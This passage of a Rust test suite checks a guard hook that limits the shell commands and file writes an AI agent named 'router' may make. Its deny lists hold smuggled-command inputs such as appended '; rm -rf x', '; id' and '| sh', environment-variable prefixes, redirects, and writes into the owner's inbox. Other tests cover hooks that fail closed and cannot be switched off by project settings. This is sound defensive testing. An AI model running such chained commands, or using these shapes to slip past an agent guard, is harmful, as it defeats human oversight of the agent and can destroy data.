    assert!(guard_event_in(ev("Bash", serde_json::json!({"command": "git push origin HEAD"})), Some("app")).is_some());
    // A worker's session is never judged here, in app mode or not.
    assert_eq!(guard_event_in(serde_json::json!({"agent_type": "worker", "tool_name": "AskUserQuestion", "tool_input": {}, "cwd": "/r"}), Some("app")), None);
}

/// E-APPTALK.W3 (DEC-90): the router runs exactly `inbox wait`, the watch on the owner's inbox, and never
/// writes there itself: no Write reaches the app folder, no Bash shape carries a redirect, a copy or a
/// variable that would move the place the script reads.
#[test]
fn the_router_runs_only_inbox_wait_and_writes_nothing_into_the_owners_inbox() {
    assert_eq!(bash("keel router app inbox wait"), None);
    for denied in [
        "keel router app inbox",
        "keel router app inbox wait 5",
        "keel router app inbox wait --x",
        "keel router app inbox put",
        "keel router app inbox status",
        "HOME=/tmp/x keel router app inbox wait",
        "ROUTER_APP_INBOX_MAX=1 keel router app inbox wait",
        "env HOME=/tmp/x keel router app inbox wait",
        "keel router app inbox wait; id",
        "keel router app inbox wait > /tmp/x",
        "printf x > /Users/o/Library/Application Support/Keel/router/0123456789ab/inbox/1764666000000-m-0123abcd.line",
        "cp /tmp/x /Users/o/Library/Application/inbox/1764666000000-m-0123abcd.line",
        "mv /tmp/x /Users/o/Library/Application/inbox/1764666000000-m-0123abcd.line",
        "tee /Users/o/Library/Application/inbox/1764666000000-m-0123abcd.line",
        "keel router inbox post me NOTE Owner (app): message m1: x",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    let inbox = "/Users/o/Library/Application Support/Keel/router/0123456789ab/inbox";
    for p in [format!("{inbox}/1764666000000-m-0123abcd.line"), format!("{inbox}/.listening"), format!("{inbox}/read/1764666000000-m-0123abcd.line")] {
        assert!(guard("router", "Write", serde_json::json!({"file_path": p, "content": "Owner (app): message m1: x\n"})).is_some(), "Write {p}");
        assert!(guard("router", "Edit", serde_json::json!({"file_path": p, "old_string": "a", "new_string": "b"})).is_some(), "Edit {p}");
    }
}

/// E-WHOST.W1 (DEC-91): the router's spawn shape admits `--profile <id>` and an `opencode-go/<model>` name as
/// they are (no guard edit); resume stays `resume <name>` alone - a resumed worker keeps its recorded profile.
#[test]
fn guard_admits_a_spawn_with_a_profile_and_an_opencode_go_model() {
    for cmd in [
        "keel router worker spawn w1 /x/wt .router/briefs/b.md opencode-go/glm-5.3 --profile opengo",
        "keel router worker spawn w1 /x/wt .router/briefs/b.md opencode-go/kimi-k3 --profile opengo --role planner",
        "keel router worker spawn w1 /x/wt .router/briefs/b.md opus --profile default --review",
    ] {
        assert_eq!(bash(cmd), None, "{cmd}");
    }
    for cmd in ["keel router worker resume w1 --profile opengo", "keel router worker spawn w1 /x/wt b.md m --profile \"o\""] {
        assert!(bash(cmd).is_some(), "{cmd}");
    }
}

/// E-SANDTRIM.W2 (DEC-88 amended, UC-ROUTE-6) and E-RUNFIX.W3: the router reads, approves and revokes a worker's
/// refused command in three plain shapes - a worker name, a request number of 1-4 digits, a lowercase sha256, an
/// optional --minutes of 1-3 digits and an optional --net in either order; the launcher checks the rest. The
/// network ask a request's first line makes is only runnable through the router's own `approve ... --net`, so the
/// guard must admit it (epic review round 1, finding 1). Every near miss is denied with the whitelist message.
#[test]
fn the_guard_admits_request_approve_and_revoke_in_their_plain_shapes_only() {
    let sha = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    for ok in [
        "keel router worker request w1".to_string(),
        "keel router worker request w1 3".into(),
        "keel router worker request e-sandtrim-w2-build 9999".into(),
        format!("keel router worker approve w1 3 {sha}"),
        format!("keel router worker approve w1 3 {sha} --minutes 240"),
        format!("keel router worker approve w1 3 {sha} --minutes 1"),
        // E-RUNFIX.W3: a network ask, with and without a limit, in either order
        format!("keel router worker approve w1 3 {sha} --net"),
        format!("keel router worker approve w1 3 {sha} --minutes 120 --net"),
        format!("keel router worker approve w1 3 {sha} --net --minutes 120"),
        "keel router worker revoke w1".into(),
        "keel router worker revoke w1 3".into(),
    ] {
        assert_eq!(bash(&ok), None, "denied {ok:?}");
    }
    for no in [
        format!("keel router worker approve w1 3 {}", sha.to_uppercase()),
        format!("keel router worker approve w1 3 {}", &sha[..63]),
        format!("keel router worker approve w1 3 {sha}0"),
        format!("keel router worker approve w1 3 {sha} --minutes"),
        format!("keel router worker approve w1 3 {sha} --minutes 1000"),
        format!("keel router worker approve w1 3 {sha} --minutes=240"),
        // E-RUNFIX.W3 near misses: --net is a bare flag, once, never with a value or a repeat
        format!("keel router worker approve w1 3 {sha} --net --net"),
        format!("keel router worker approve w1 3 {sha} --net=1"),
        format!("keel router worker approve w1 3 {sha} --net --net --minutes 120"),
        format!("keel router worker approve w1 3 {sha} --minutes 120 --minutes 120 --net"),
        format!("keel router worker approve w1 3 {sha} --minutes 120 --net extra"),
        format!("keel router worker approve w1 12345 {sha}"),
        format!("keel router worker approve w1 {sha}"),
        format!("keel router worker approve w1 3 {sha} extra"),
        format!("keel router worker approve W1 3 {sha}"),
        format!("keel router worker approve 'w1' 3 {sha}"),
        format!("keel router worker approve w1 3 \"{sha}\""),
        "keel router worker approve w1 3 $SHA".to_string(),
        format!("keel router worker approve w1 3 {sha}; git push"),
        format!("keel router worker approve w1 3 {sha} > x"),
        "keel router worker request w1 12345".into(),
        "keel router worker request w1 3 4".into(),
        "keel router worker request".into(),
        "keel router worker request w1 3 > x".into(),
        "keel router worker request w1 3; rm -rf x".into(),
        "keel router worker request 'w1'".into(),
        "keel router worker request $W".into(),
        "keel router worker revoke w1 3 extra".into(),
        "keel router worker revoke w1 12345".into(),
        "keel router worker revoke w1 --all".into(),
        "keel router worker revoke w1 3 | sh".into(),
    ] {
        let why = bash(&no).unwrap_or_else(|| panic!("admitted {no:?}"));
        assert!(
            why.contains("keel router worker request <name> [<n>]|approve <name> <n> <sha256> [--minutes <m>] [--net]|revoke <name> [<n>]"),
            "{no:?}: {why}"
        );
    }
}

/// E-SANDTRIM.W2: .claude/settings.json allows the three approval shapes by prefix; the guard bounds them.
#[test]
fn the_router_settings_allow_the_three_approval_shapes() {
    let allow: Vec<String> = settings()["permissions"]["allow"].as_array().unwrap().iter().map(|a| a.as_str().unwrap().to_string()).collect();
    for m in ["request", "approve", "revoke"] {
        let line = format!("Bash(keel router worker {m} *)");
        assert_eq!(allow.iter().filter(|a| **a == line).count(), 1, "{line} missing or doubled");
    }
}

/// E-APPBUNDLE.W4: the router's tools are one bare word, `keel router <tool> ...`. The old script paths, a path to
/// keel, a variable in front, a `..` anywhere in a tool's arguments and the workers' `scratch` tool are refused; a
/// plugin-named router ("keel:router") is judged as the router, and a worker or any other agent passes untouched.
#[test]
fn the_router_runs_only_the_bare_word_keel_router_and_a_namespaced_router_is_judged_too() {
    for ok in [
        "keel router worker status",
        "keel router worker spawn n /w .router/briefs/n.md opus",
        "keel router app show items",
        "keel router watch signed 1a2b3c4",
        "keel router inbox status",
        "keel router notify --check",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for denied in [
        "scripts/router-worker.sh status",
        "scripts/router-app.sh show items",
        "scripts/router-watch.sh signed 1a2b3c4",
        "scripts/router-inbox.sh status",
        "scripts/notify-owner.py --check",
        "/usr/local/bin/keel router worker status",
        "./keel router worker status",
        "~/.keel/bin/keel router worker status",
        "KEEL_HOME=/tmp keel router worker status",
        "env keel router worker status",
        "sh keel router worker status",
        "keel router worker status ../x",
        "keel router app show items ../x",
        "keel router worker",
        "keel router",
        "keel router scratch new",
        "keel router scratch init /tmp/x",
        "keel router guard",
        "keel router worker status;id",
        "keel routerworker status",
        "keel  router worker status",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    let denied_for = |agent: &str, cmd: &str| guard(agent, "Bash", serde_json::json!({ "command": cmd })).is_some();
    for router in ["router", "keel:router", "any-plugin:router"] {
        assert!(denied_for(router, "rm -rf x"), "{router} is not judged as the router");
        assert!(denied_for(router, "keel router scratch new"), "{router} may run the workers' scratch tool");
        assert!(guard(router, "Edit", serde_json::json!({"file_path": "/r/x"})).is_some(), "{router} may Edit");
        assert!(!denied_for(router, "keel router worker status"), "{router} may not run the launcher's status");
    }
    for other in ["worker", "keel:worker", "watchdog-x", "routerx", "router:x", "my-router", "", "Explore"] {
        assert!(!denied_for(other, "rm -rf x"), "{other:?} is judged as the router");
        assert!(guard(other, "Edit", serde_json::json!({"file_path": "/r/x"})).is_none(), "{other:?} was denied an Edit");
    }
}

/// E-APPBUNDLE.W4, W5: the router's settings are the Keel folder's `settings/router.json` (the template the app ships;
/// Keel's own repo holds none of its own since W5) and its three hooks find their scripts in the Keel folder -
/// `$KEEL_HOME`, else `~/.keel/app` - failing closed when the folder is missing.
#[test]
fn the_shipped_router_settings_find_their_hooks_in_the_keel_folder_and_bind_the_guard() {
    let template = settings();
    assert!(!root().join(".claude/settings.json").exists(), "Keel's repo carries no router settings of its own");
    assert!(!root().join(".claude/agents/router.md").exists(), "the router's persona lives in templates/agents/, the bundle's source");
    // review H1: main's launcher refuses a worktree without .claude/agents/worker.md until this epic is on main, so the
    // repository keeps that one copy, equal to the source; the epic close removes it (project-router, "The Keel folder on this Mac")
    assert_eq!(
        std::fs::read(root().join(".claude/agents/worker.md")).unwrap(),
        std::fs::read(root().join("templates/agents/worker.md")).unwrap(),
        "the transition copy of the worker persona drifted from templates/agents/worker.md"
    );
    // review H4: a project's own settings and agents still load for the router and the workers, so their paths stay owner-reviewed
    let cfg = std::fs::read_to_string(root().join(".keel/config.toml")).unwrap();
    let rule_bearing = cfg.lines().find(|l| l.starts_with("rule_bearing")).unwrap();
    for p in [".claude/settings.json", ".claude/settings.local.json", ".claude/agents/"] {
        assert!(rule_bearing.contains(&format!("\"{p}\"")), "{p} must stay rule-bearing: {rule_bearing}");
    }
    assert_eq!(template["agent"], "router");
    // review H4: a project's own settings load too (--setting-sources project,local), and a file there that switches hooks off
    // would blind the guard; the router's settings, which rank above them, pin the switch off and never name the managed one
    assert_eq!(template["disableAllHooks"], false, "the router's settings pin hooks on");
    assert!(template.get("allowManagedHooksOnly").is_none() && template.get("allowManagedPermissionRulesOnly").is_none());
    let hook = |event: &str, i: usize| template["hooks"][event][i]["hooks"][0]["command"].as_str().unwrap().to_string();
    let (guard_hook, file_hook, reload_hook) = (hook("PreToolUse", 0), hook("PreToolUse", 1), hook("SessionStart", 0));
    for (h, script) in [(&guard_hook, "router-guard.jq"), (&file_hook, "router-file-guard.sh"), (&reload_hook, "router-reload.sh")] {
        assert!(h.starts_with("k=${KEEL_HOME:-$HOME/.keel/app}; "), "{h}");
        assert!(h.contains(&format!("\"$k/scripts/{script}\"")), "{h}");
        assert!(!h.contains("CLAUDE_PROJECT_DIR") && !h.contains("$d/"), "a hook still looks in the project: {h}");
    }
    assert!(guard_hook.contains("exit 2") && file_hook.contains("exit 2"), "the guards fail closed");
    // the guard hook runs the shipped guard from the folder: a folder with none denies, a folder with it judges
    let d = TempDir::new().unwrap();
    let run = |k: &Path, stdin: &str| {
        let mut p = common::cmd("sh")
            .args(["-c", &guard_hook])
            .current_dir(d.path())
            .env("KEEL_HOME", k)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .unwrap();
        std::io::Write::write_all(&mut p.stdin.take().unwrap(), stdin.as_bytes()).unwrap();
        p.wait_with_output().unwrap()
    };
    let ev = serde_json::json!({"agent_type": "router", "tool_name": "Bash", "tool_input": {"command": "rm -rf x"}, "cwd": "/r"}).to_string();
    let o = run(&d.path().join("no-such-folder"), &ev);
    assert_eq!(o.status.code(), Some(2), "{o:?}");
    assert!(String::from_utf8_lossy(&o.stderr).contains("tool call denied"), "{o:?}");
    let k = d.path().join("keel");
    keel_folder(&k);
    let o = run(&k, &ev);
    assert!(o.status.success() && String::from_utf8_lossy(&o.stdout).contains("\"permissionDecision\":\"deny\""), "{o:?}");
}
